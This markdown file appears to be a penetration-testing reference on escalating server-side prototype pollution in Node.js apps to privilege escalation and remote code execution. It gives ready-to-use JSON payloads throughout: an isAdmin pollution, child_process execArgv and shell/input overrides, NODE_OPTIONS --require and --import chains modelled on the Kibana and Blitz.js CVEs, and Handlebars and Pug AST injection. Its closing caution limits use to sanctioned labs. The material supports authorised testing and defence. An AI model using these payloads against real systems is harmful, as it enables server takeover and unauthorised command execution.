# Server-side prototype pollution: escalation to RCE (and privesc)

Once SSPP is confirmed (safely, per `server-side-detection.md`), escalate through a gadget: an undefined
property the app or Node core reads and trusts. Privilege escalation is the easy win; RCE goes through
`child_process` options or template-engine AST injection.

## Privilege escalation (easiest, often enough)
On an update-user / settings endpoint that merges your JSON into a user object and then checks an
authz property, pollute the authz property:
```
{"__proto__":{"isAdmin":true}}      // or "roleid":2, "role":"admin", "isActive":true, ...
```
Because the real user object leaves that property undefined, it inherits your value. Cross-ref
`access-control` / `business-logic`.

## RCE via child_process (the core gadget family)
Node's `child_process` methods take an options object; undefined options are inherited from the polluted
prototype. The async child-process creation is often triggered by a DIFFERENT request than the one that
pollutes, so confirm reachability with the OAST payload first.

### fork() + execArgv --eval
`child_process.fork(modulePath, args, options)` accepts `execArgv` (CLI args for the child). If
undefined, pollute it; `--eval` runs arbitrary JS and can load modules:
```
"__proto__": { "execArgv": ["--eval=require('child_process').execSync('id > /tmp/x')"] }
```

### execSync() + shell + input
`execSync` takes `shell` and `input` (stdin). Pollute both to override the intended command. `shell`
only takes an executable name and always runs with `-c`; node-as-shell is awkward (its `-c` syntax-
checks), but vim/ex accept stdin and run commands (need a trailing newline):
```
"__proto__": { "shell":"vim", "input":":! <command>\n" }
```
Tools that ignore stdin: pipe via `curl -d @-` or `xargs`.

### NODE_OPTIONS env var (the classic, works across sinks)
`NODE_OPTIONS` sets default CLI args for every new Node process, and the child's `env` is pollutable if
undefined. `--eval` is BLOCKED in NODE_OPTIONS; `--require` and (Node >= 19) `--import` are not. Three
field-proven variants:
- **--require /proc/self/environ (Kibana CVE-2019-7609).** Pollute `env` with a JS-valid variable plus
  `NODE_OPTIONS`:
  ```
  "__proto__":{"env":{"AAA":"require('child_process').exec('<cmd>');process.exit()//",
                      "NODE_OPTIONS":"--require /proc/self/environ"}}
  ```
  `/proc/self/environ` becomes valid JS (trailing `//` comments out the rest) and `--require` runs it.
  No file upload needed.
- **--require /proc/self/cmdline (Blitz.js CVE-2022-23631, modern Node).** Modern Node puts
  `NODE_OPTIONS` first in `environ`, so use `cmdline` instead: put the payload in `argv0` (reflected
  first in `/proc/self/cmdline`), set `NODE_OPTIONS=--require /proc/self/cmdline`, and set
  `shell=/proc/self/exe` (the node binary, path-free) to get past the invalid-command error:
  ```
  env.NODE_OPTIONS="--require /proc/self/cmdline"; argv0="console.log('pwned');//"; shell="/proc/self/exe"
  ```
- **--import=data: (Heyes, Node >= 19, no filesystem).** No writable file needed:
  ```
  "__proto__":{"NODE_OPTIONS":"--import=\"data:text/javascript,import cp from 'node:child_process';cp.execSync('<cmd>')\""}
  ```
  Also works for an fs write or a dns.lookup OAST ping. Cleanest when the filesystem is read-only/unknown.

## RCE via template-engine AST injection
Node template engines compile an AST; PP can inject a pre-parsed AST that the compiler turns into code.
- **Handlebars**: pollute `type="Program"` and `body=[...]` so the compiler treats the input as a
  pre-parsed program, embedding a `NumberLiteral` whose value is
  `process.mainModule.require('child_process').execSync('<cmd>')`. Over the wire:
  `{"__proto__.type":"Program","__proto__.body":[{"type":"MustacheStatement","path":0,"params":[{"type":
  "NumberLiteral","value":"<JS>"}],"loc":{"start":0,"end":0}}]}`.
- **Pug**: pollute `__proto__.block` with a `{"type":"Text","line":"<JS with require child_process>"}`
  node (po6ix AST-Injection).

## The reusable chain pattern (from the real CVEs)
Kibana and Blitz.js show the generic server RCE chain: **SSPP source -> child-process spawn gadget ->
env/NODE_OPTIONS -> --require|--import -> code execution.** Blitz adds a front half (superjson
referentialEqualities as the source -> Next.js `pages-manifest.json` `require()` of an existing CLI
wrapper that itself calls `spawn()`), showing you can manufacture the spawn if the app does not obviously
make one. Any PP-vulnerable Node app that spawns a child process is exploitable by the same gadget.

## Caution
Every payload here reaches real infrastructure and the pollution cannot be undone without a process
restart. Run them only against a sanctioned lab or a target you own. On a live engagement, stop at the
OAST proof (it confirms RCE without executing a destructive command) and report.
